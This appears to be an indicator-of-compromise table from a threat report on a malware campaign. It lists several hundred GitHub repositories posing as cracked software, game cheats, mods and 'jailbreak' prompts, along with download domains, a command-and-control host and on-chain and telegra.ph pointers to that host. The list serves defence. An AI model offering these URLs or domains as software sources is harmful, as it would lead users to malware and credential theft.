| url | `https://github.com/JumperCrater/pump-fun` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MechanicClaim/total-commander` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/mortalswanstrait/wise-care` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/DeimosPhobos666/office-suite-validator` | GitHub repository accepted as a lure of this case |
| url | `https://github.com/rimoharp/melodyne-5` | GitHub repository accepted as a lure of this case |
| domain | `ps-ps.cc` | Domain that lure repository READMEs named as the place to download from |
| domain | `git-software.cc` | Domain that lure repository READMEs named as the place to download from |
| domain | `quickrun31.cc` | Domain that lure repository READMEs named as the place to download from |
| domain | `appget29.tools` | Domain that lure repository READMEs named as the place to download from |
| domain | `log.travelvault.today` | Command-and-control host recovered by decrypting a value stored in the sample |
| url | `https://telegra.ph/Canvas-grove-11-19` | Public page holding an encrypted pointer to the command-and-control host in linked_to |
| contract_address | `0x45a7B8fAec623508bd68be535Cc7618f283ddB48` | Smart contract holding an encrypted pointer to a command-and-control host |
| url | `https://github.com/Unitphisignify/xswodvro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/driftcuttlefishjump/Serato-DJ-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/armorsurgeonstill7/Clion` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PlotOtokageRespect/GrayKet` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ceilingforemanrank/CapCut-for-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BowyerSqueeze/Avid-Media-Composer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/fuserainday80/AOMEI-Backupper` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Sandstonetenoutfit/Cinebench` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Crestchadome/VoiceChanger` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Ninjaclaplunder36/AnyDesk` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/rainfrogrectifier41/Avid-Media-Composer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/rainfrogrectifier41/Autodesk-3ds-MAX` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/LimestoneCaptain/FabFilter-Total` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PinkTrackDesignate/Movavi-Video-Editor-Plus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ApparitionElkCorrect/Wise-Care` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Colorstoserver/Movavi-Effects` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ShopkeeperConnector/Wise-Registrity` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/frostaxetrough/Designcenter-NX` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/WraithTellerSpout/Autodesk-3ds-MAX` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/LevelSparkRecognize/Ashampoo-WinOptimizer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Flashbylevel/FabFilter-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BlueProvostCrush/Quicken-Deluxe` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Volumetheboutique/Directory-Opus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ViceAdvocate/ArchiCAD` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MajorShaperCultivate/Acronis` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MajorShaperCultivate/Ableton-Live-12` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BottomHeronEradicate/Movavi-Screen-Recorder` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/FollowerPruner/Melodyne-5` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/UnicornShade/PHP-Storm` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Demonsemarvel/Auslogics` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Icechiponder/SoundPad` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MortalGoldsmith40/Autodesk-Revit` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Topunderfeel/Ableton-Live-12` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Topunderfeel/Acronis` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/StoneParakeet/Movavi-Video-Suite-Plus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/EastShipperRestore/SonyVegas` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/beastofficerfollow/Movavi-Photo-Editor` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/LizardScissors/Adobe-Acrobat-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/metropolisorioletap/Adobe-InDesign` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/metropolisorioletap/Actual-Multiplie-Monitors` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Lineureliminate/HitFilm` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PillarStreamPipe/Burning-Studio` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Matterwithinbastion/Data-Grip` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/GaleVeterinarian/Power-Director` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/DimCommercialFactory/Start11` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/GlueRealmProduce/Cellebrite-UFED` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/EmirOvercome/Adobe-After-Effects` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MagicArbiter/Easy-Worship` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PersonalityWalker/Movavi-Converter` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/AdmiralDiscriminate/Photo-Commander` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/holeconductorcrush/Kontakt-8` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/hubdragonminaret/VoiceMod` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Windaurotation/Canva-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Windaurotation/Better-Discord` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Capitalaosteeple24/sbzjbgdy` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/kindguruboost/Data-Grip` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/HiddenSparrowMinaret/Wise-Registrity` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/FoalShrink50/Movavi-Effects` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Weavebennurture/Burning-Studio` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Weavebennurture/Avid-Media-Composer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Lineinmonitor/Ozone-12-Advanced` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PortionHelmsman/Movavi-Converter` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ashcustodiandolmen/Cinebench` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/TrackViceCraft/Movavi-Video-Editor-Plus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BayAssociate/Directory-Opus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/sharpbytekey/Movavi-Video-Suite-Plus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SavageSamuraiTuck/CorelDraw` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PeltPythonCall/GrayKet` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Griffinlyatreasure85/Cellebrite-UFED` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Thornonanchorage/Ashampoo-WinOptimizer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MarshalTrench/SonyVegas` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/snatchbytesalvage/CCleaner-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SaboteurClip/Rufus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/JoinBardColonnade/RX-11-Audio-Editor` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PlanetPhaseRaid/VoiceMod` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Openbygather/Movavi-Photo-Editor` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ScrewDiverHike/Power-Director` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Ratiokrunote/Movavi-Converter` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SlateElementalist/SystemCare-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Minotaurtruflex/Microsoft-Project` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MelodySwimmer/Ultra-Edit` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Openyodepict/Movavi-Video-Editor-Plus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/EssenceConductor/Movavi-Video-Suite-Plus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/crimsonoriolehovel/Movavi-Effects` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/HornbillJournal/Photo-Commander` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/TarantulaKnow/Movavi-Screen-Recorder` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/StreetGateChisel/Uttorent` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PathTailorRadial/StartAll-Back` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/portalthunderphase/Movavi-Photo-Editor` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ExistenceProduction/Auslogics` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PaintShrimpDawn/Canva-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MailJudgeView/SoundPad` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Ponddergenerate/Movavi-Video-Suite-Plus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ChainWizardAura/Cinebench` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SmartThunderDisplay/Movavi-Screen-Recorder` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/FlowBeetle94/Autodesk-Revit` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Towerthroughlabel/FabFilter-Total` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BlacksmithColumn/AOMEI-Backupper` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/FaceDuckStove/CapCut-for-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ringorcastay/Ashampoo-WinOptimizer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SerpentCleric/Uttorent` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/volumesamuraichill/SystemCare-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/NightBiomancer/Cellebrite-UFED` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Grandmasterofend/Melodyne-5` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/mudcoxswainpit/Movavi-Converter` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/GiraffeCondense/Burning-Studio` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ShoreRealm72/RX-11-Audio-Editor` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/WharfStarHike/Wise-Registrity` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BladesmithFirewall/KeyShot-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/GraphLoopGame/FabFilter-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/DragonHokageDecoder/Total-Commander` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Tracksiawning/VoiceMod` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/chaindictatorpalace/AnyDesk` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Obsidiangrohoist/HitFilm` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Ditcharbarrier/ExitLag` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/FigureNetworkConsole/Movavi-Video-Editor-Plus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/FenceSpinnerGuide/Rufus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/bittsuchikagelaud/Avid-Media-Composer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Earthyodeliver16/Power-Director` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/StreetMarine/Autodesk-3ds-MAX` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/FinalJourneyman/Movavi-Effects` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/megasheriffswell/Photo-Commander` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ClawFollowerMall/Chief-Architect-Premier` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/torrentclassbay/SonyVegas` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/oillovebirdbuild/Total-Commander` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ProviderRelease64/WinUtilits` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/pentagongeneralgaze/VoiceChanger` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PheasantMetro/Uttorent` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/opticantbarrow/Ultra-Edit` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/silverofficialdusk/Easeus-Todo-Backup-For-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/sparkfiremancollar21/Microsoft-Project-For-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BetaChampionTitle/Coreldraw-For-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/StitchSerfJump/Microsoft-Visio-For-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/DeckhandIgnite/Davinci-Resolve-Studio-For-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ElementalistTurbine/Ccleaner-Professional-For-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MudTsuchikage/Fl-Studio-For-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/OrangeSaviorImagine/Abbyy-Finereader-Pdf-For-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Velocityatrhythm/Autodesk-3ds-Max-For-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MortarBeetleStyle/Autocad-For-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/CatchArtisanDone86/Movavi-Video-Editor-For-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Sandsisupervise20/Adobe-Premiere-Pro-For-Windows-And-Macos` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/gleameconomicjetty/Adobe-Indesign-For-Windows-And-Macos` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ManeSwordGraph/Adobe-Lightroom-Classic-For-Windows-And-Macos` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Cachewithinmake/GTA6-Preload-PC` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SageAdapter8/Rob-Run-Mod-Menu` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Weavedrobless13/Actual-Multiplie-Monitors` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Weavedrobless13/Acronis` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Wireearadial/Adobe-After-Effects` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Wireearadial/Actual-Multiplie-Monitors` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/WharfBeetleGallery37/Acronis` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/WharfBeetleGallery37/Ableton-Live-12` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ShaleNurseBurst/Wise-Registrity` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ManufacturingTurbine/Serato-DJ-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BondFletcher/Ashampoo-WinOptimizer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/angleartisanstitch/SystemCare-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/JoinDamselReduce/Movavi-Video-Suite-Plus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/beastcrewmanraise56/AutoCad` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/CaptainFurnish/AOMEI-Backupper` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/celestialsteamsupply/Movavi-Video-Suite-Plus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PathSwallowLock/Wise-Care` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BrokerSpiral/CapCut-for-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/convergeattorneyquay/Claude-Jailbreak-Prompt` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Holeyospindle/Movavi-Effects` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Polygonglicavity/FL-Studio` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Sandstonelunamode/Autodesk-Revit` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MatrixSeaCode25/SketchUp-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/HarborAxolotl/Kontakt-8` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/StoragePupaAgitate/CorelDraw` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Magicvanmemorialize/Quicken-Deluxe` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/OfficialHook/VoiceChanger` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/NoviceBandage/Ashampoo-Uninstaller` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/TrapSilversmith/KeyShot-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/beamcrystalplunder/Actual-Multiplie-Monitors` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/CassowaryMansion/Autodesk-CFD` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BadgeHealerConverter/Adobe-After-Effects` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Fabledandtrowel/Claude-Jailbreak-Prompt` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ExaMajorYell/FabFilter-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SphereIguana8/AutoCad` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/legendaryturkeyspark/Ozone-12-Advanced` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/azurepikemandivide/GrayKet` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/GraphSoldierPergola/Instagram-Liker-Bot` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/DensityCooper/Designcenter-NX` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/FlowScorpion/HitFilm` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Feelingubattle/FL-Studio` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Characternearequip/CCleaner-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/mintconductorzen/SonyVegas` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/colonylightsever/Cinebench` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/bodyconquerorclimb/Adobe-Substance-3d` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/heightsongsouk/Microsoft-365` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Cacheacrossregain/Auslogics` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/phantombudgiesheave/Wise-Registrity` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Arenadensocket/Data-Grip` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ChampionHaulerFlue/Burning-Studio` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Ensignchetrap/Easy-Worship` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/NightingaleHinge/CCleaner-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/FabledEmpressFree19/FabFilter-Total` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Coaliocontact/Chief-Architect-Premier` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/hornsurgeontweezers/Movavi-Converter` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/anglemayorwinch30/ArchiCAD` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Topazchosouk/Autodesk-Inventor` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BarbTernCrack/Acronis` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/wyrmlawyerberth/Catia-Cad` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Highwayphomoon/Microsoft-Visio` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Dockuafill99/Directory-Opus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BeamHornetStation/Adobe-Photoshop` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/OceanViceIgnite97/Cinebench` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/DustInterest/Ashampoo-WinOptimizer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Captureglewharf/Autodesk-Inventor` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/stratumvaporrecall/Melodyne-5` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/OperativeNegotiator/WinUtilits` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Ambereuform65/Adobe-Acrobat-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MagentaMonetary/PHP-Storm` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Stuccoflarear/Burning-Studio` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/GraspEmissaryKiln/Ads-Blocker` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Mortalveamend/StartAll-Back` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/cascadefireflychill/Instagram-Liker-Bot` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/DecaStudentIncrease/Data-Grip` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/GripEmuSupply/FabFilter-Total` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MarineBridge/RX-11-Audio-Editor` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Centisaintpuzzle/Autodesk-Revit` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/TheaterOcean/ExitLag` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/beattestingdisplay/Directory-Opus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/CenterBorder/Imei-Repair` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Hidefitzoscillate/Microsoft-Project` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/HectoGoldsmith/Melodyne-5` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Copperrutrim/AnyUnlock` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/beachactivistmanor/Adobe-Audition` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/tunnelowlcutters/Display-Fusion` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/TrueSkyTassel/Auslogics` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/flattoucanphase/GrayKet` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/CommercialRuminate/Autodesk-CFD` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PurpleStationCharge/AnyDesk` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/exajackdawmall/ExitLag` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/LimestoneTellerHover/Serato-DJ-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BasiliskBrakemanMoon/ArchiCAD` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/barrierpilotcatalog/Ads-Blocker` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/NodeRajaCrater/Cellebrite-UFED` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/trueparakeetadmire63/AOMEI-Backupper` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/NinjaLynxFlow/SystemCare-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/VectorMotorman/Clion` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/monsterroguecontinue/Start11` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Monstereuraise/Audition-Pc` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/WraithSheikh/stellar-recovery-hard-disk` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/FuseVanquisher/dex-screener-crypto-analytics` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/GhostMeadowlark/EaseUS-Todo-Backup` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/WeightAlbatross/Uipath-Studio` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/LoopPresident/aion-2-bot-auto-farm-optimizer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Portionshuupgrade/wardogs-cheat-game-trainer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/leveetempoemancipate/Power-Bio-PC-Full` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/GlowPolitician/rust-scripts-automation-tools` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Tabooonchain/slay-the-spire-2-mods` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/LookoutVisionRivet/path-of-exile-2-bot` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/momentumtiername/-xsplit-broadcaster` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PharaohManage/construct3` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PinTechnicianBang/ets2-mods-trainer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PhysicianDominate/marvel-rivals-skin-changer-tools` | GitHub repository recorded as a lure for the delivery host in linked_to |
